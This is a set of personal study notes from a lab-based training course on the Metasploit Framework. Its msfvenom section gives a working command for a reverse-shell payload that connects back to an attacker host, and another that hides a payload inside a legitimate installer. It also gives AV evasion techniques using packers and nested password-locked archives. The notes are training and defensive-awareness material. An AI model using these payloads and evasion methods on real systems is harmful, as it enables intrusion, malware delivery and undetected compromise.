# Using the Metasploit Framework (HTB Academy)

| | |
|---|---|
| Platform | HTB Academy |
| Module | Using the Metasploit Framework |
| Date | 2026-12-17 |
| Key techniques | Importing/porting MSF modules, msfvenom payloads, multi/handler, Local Exploit Suggester, local privesc, firewall + IDS/IPS/AV evasion, MSF6 changes |

## Summary

Module notes on the back half of the Metasploit module: writing and importing custom modules, generating payloads with msfvenom, catching them with multi/handler, escalating with the Local Exploit Suggester, and evading firewalls / IDS / IPS / AV. Ends with the MSF6 (Aug 2020) changes and why they matter for evasion.

> No module answers, flags or lab credentials here, following HTB Academy's rules.

## Writing & importing modules

Two ways to get new modules:

| Method | When |
|---|---|
| `msfupdate` / full update | want ALL latest exploits (must be pushed to the official Metasploit GitHub branch) |
| Manual download + drop in folder | just want one specific module |

Finding them:
- **ExploitDB** web → filter by the **MSF tag** → only Metasploit-ready scripts.
- CLI: `searchsploit nagios3`
- `.rb` = Ruby = usually msfconsole-ready (but not always — some Ruby scripts have no MSF-compatible code).
- `searchsploit -t Nagios3 --exclude=".py"` → filter out non-ruby.

Installing a downloaded module:

```bash
cp ~/Downloads/9861.rb /usr/share/metasploit-framework/modules/exploits/unix/webapp/nagios3_command_injection.rb
```

- Default module dir: `/usr/share/metasploit-framework/`
- Home symlink: `~/.msf4/` (may need to `mkdir` matching subfolders so msfconsole finds it).
- Then in msfconsole: `reload_all` → `use <module-path>` → `show options`.

**Naming rules** (break these = errors): snake_case, alphanumeric + underscores, **no dashes**. e.g. `nagios3_command_injection.rb`.

### Porting a script into a module

- Need **Ruby**; MSF modules use **hard tabs**.
- Don't start from scratch — copy an existing module in the same category as boilerplate (example used the Bludit exploit).

Key parts of a module:

| Part | Does what |
|---|---|
| `include` (mixins) | pulls in functionality, swap for the ones you need |
| `initialize` / `update_info` | name, description, authors, CVE, refs, targets |
| `register_options` | options (RHOSTS, USER, PASS, wordlists...) |
| exploit code | the actual PoC |

Common mixins:

| Mixin | Purpose |
|---|---|
| `Msf::Exploit::Remote::HttpClient` | act as HTTP client vs an HTTP server |
| `Msf::Exploit::PhpEXE` | generate first-stage php payload |
| `Msf::Exploit::FileDropper` | transfer files + cleanup after a session |
| `Msf::Auxiliary::Report` | log data to the MSF DB |

Useful option swap: `OptString` (single value) → `OptPath` (points to a wordlist) when the module needs to brute-force instead of taking one password.

## MSFVenom

Merge of the old **MSFPayload** (made shellcode) + **MSFEncode** (encoded it — clean bad chars, dodge old AV). One tool now, same power, less hassle. Encoding for AV evasion is mostly dead against modern heuristic/ML AV.

Worked example — FTP (anon) → IIS web server → `.aspx` reverse shell:

| Step | Command |
|---|---|
| make payload | `msfvenom -p windows/meterpreter/reverse_tcp LHOST=10.10.14.5 LPORT=1337 -f aspx > reverse_shell.aspx` |
| upload via ftp | `put reverse_shell.aspx` |
| start listener | `msfconsole` → `use multi/handler` |
| set listener | `set LHOST`, `set LPORT 1337`, `run` |
| trigger | visit `http://<ip>/reverse_shell.aspx` (blank page = working) |
| caught | `meterpreter >` session opens |

msfvenom flags:

| Flag | Means |
|---|---|
| `-p` | payload |
| `LHOST` / `LPORT` | your IP / port (where the shell connects back) |
| `-f` | format (aspx, exe, php, elf, war, raw...) |
| `-e` | encoder (e.g. `x86/shikata_ga_nai`) |
| `-i` | encode iterations |
| `-x` | legit template exe to embed the payload into |
| `-k` | keep the template app running (payload runs in a separate thread) |
| `-a` | arch · `-o` output file |

### Privilege escalation (Local Exploit Suggester)

Landed as a weak user (`IIS APPPOOL\Web`) → escalate. The suggester scans the box and lists local exploits that might work:

```
use post/multi/recon/local_exploit_suggester
set session <id>
run
```

Test them one by one — not all checks are accurate. In the example `bypassuac_eventvwr` failed (user not admin) but `ms10_015_kitrap0d` worked → `getuid` = `NT AUTHORITY\SYSTEM`.

## Firewall / IDS / IPS / AV evasion

Protection types:

| Type | What |
|---|---|
| **Endpoint** | protects ONE host (the AV/firewall suite on a PC or server — Avast, Nod32, BitDefender...) |
| **Perimeter** | edge devices controlling traffic public ↔ private |

**DMZ** = middle zone between inside (trusted) and the internet, where public-facing servers live.

Detection methods:

| Method | How |
|---|---|
| **Signature-based** | match against known attack patterns; 100% match = alarm (most AV) |
| **Heuristic / anomaly** | learns a normal baseline, flags deviations |
| **Stateful protocol analysis** | flags protocols acting outside accepted definitions |
| **Live monitoring (SOC)** | humans in a Security Operations Center watching feeds |

Evasion techniques:

1. **AES-encrypted tunnels** (MSF6) — meterpreter traffic is AES encrypted + runs in memory → hides from network IDS/IPS. The file on disk can still be fingerprinted before it runs.
2. **Executable templates (`-x`)** = *backdoored executable*. Inject the payload into a real program (e.g. TeamViewer installer) to hide shellcode in legit code. Use `-k` so the app still runs normally.
   ```bash
   msfvenom windows/x86/meterpreter_reverse_tcp LHOST=.. LPORT=.. -k -x TeamViewer_Setup.exe -e x86/shikata_ga_nai -a x86 --platform windows -o out.exe -i 5
   ```
3. **Password-protected archives** — AV can't scan inside a locked archive. Example: encode → archive + password → strip `.rar` ext → archive again + password → strip ext. VirusTotal went **11/59 → 0/49**. Downside: AV dashboards flag "couldn't scan (password locked)" so an admin may inspect manually.
4. **Packers** — compress payload + exe + decompression stub into one file that unpacks at runtime (UPX, Themida, MPRESS, Enigma Protector...).
5. **Exploit coding** — randomize buffer patterns to break IDS/IPS signatures; avoid obvious NOP sleds; vary the `Offset`. Test in a sandbox — usually one shot on a real assessment.

Baseline check: `msf-virustotal -k <API key> -f <file>` → detection count across ~60 AV engines.

**Offset** (buffer overflow): the exact number of filler bytes before you reach the saved return address. Fill the buffer to the offset, then the next bytes overwrite where execution jumps → point it at your shellcode. Wrong offset = crash, no shell. Randomizing it also varies the buffer pattern, breaking signature matches.

## MSF6 updates (Aug 2020)

⚠️ MSF6 breaks MSF5 — old sessions and MSF5-generated payloads don't work with MSF6 comms.

- **End-to-end encryption** across all 5 meterpreter types (Windows, Python, Java, Mettle, PHP).
- **SMBv3 client support** + SMBv3 encryption → harder signature detection.
- **Polymorphic Windows shellcode** — static gen replaced with a randomization routine that shuffles instructions each time.
- All meterpreter comms use **AES**.
- Cleaner artifacts: DLLs resolve functions by **ordinal** not name; `ReflectiveLoader` export no longer sits as text; meterpreter commands encoded as **integers** not strings.
- Plugins: **Mimikatz → Kiwi** (loading mimikatz now loads kiwi).

## Lessons learned

- **Enumerate the target before picking a payload** — `aspnet_client` in the FTP root was the tell that `.aspx` would run.
- **A landed shell is rarely privileged** — the Local Exploit Suggester turns a weak foothold into a priv-esc shortlist; just work down it.
- **Signature detection is the main thing you're dodging** — encrypt the traffic (AES tunnel), hide the file (embed in a real exe, pack it, or lock it in an archive), and randomize exploit patterns.
- **Know your versions** — MSF6 ≠ MSF5 payloads; the right encoder/arch/platform flags matter or the payload just fails.
- **Defender view:** meterpreter beacons on default ports (1337/4444 etc.), polymorphic/packed binaries and unscannable password-locked archives are themselves suspicious signals, and patching + least privilege limit how far a foothold goes.
